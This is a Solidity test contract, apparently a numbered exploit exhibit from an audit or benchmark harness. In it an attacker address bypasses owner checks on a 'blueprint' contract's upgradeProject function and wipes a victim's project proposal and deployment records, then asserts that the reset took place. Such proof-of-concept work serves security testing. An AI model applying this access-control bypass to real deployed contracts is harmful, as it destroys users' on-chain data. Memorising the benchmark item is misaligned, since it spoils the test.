// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);

        bytes32 projectA = keccak256("projA");
        bytes32 projectB = keccak256("projB");

        _setupVictimProjects(projectA, projectB);

        (, bytes32 propBefore, ) = blueprint.getProjectInfo(projectA);
        assertTrue(propBefore != bytes32(0), "proposal not set");

        (, , bytes32[] memory depBefore) = blueprint.getProjectInfo(projectB);
        assertEq(depBefore.length, 1, "deployment not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectA);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        vm.prank(ATTACKER);
        blueprint.upgradeProject(projectB);

        (, bytes32 propAfter, ) = blueprint.getProjectInfo(projectA);
        assertEq(propAfter, bytes32(0), "proposal not reset");

        (, , bytes32[] memory depAfter) = blueprint.getProjectInfo(projectB);
        assertEq(depAfter.length, 0, "deployment not reset");
    }

    function _setupVictimProjects(bytes32 projectA, bytes32 projectB) private {
        vm.startPrank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(projectA, "rec", "url");
        blueprint.createProjectIDAndDeploymentRequest(projectB, "prop", "url");
        vm.stopPrank();
    }
}
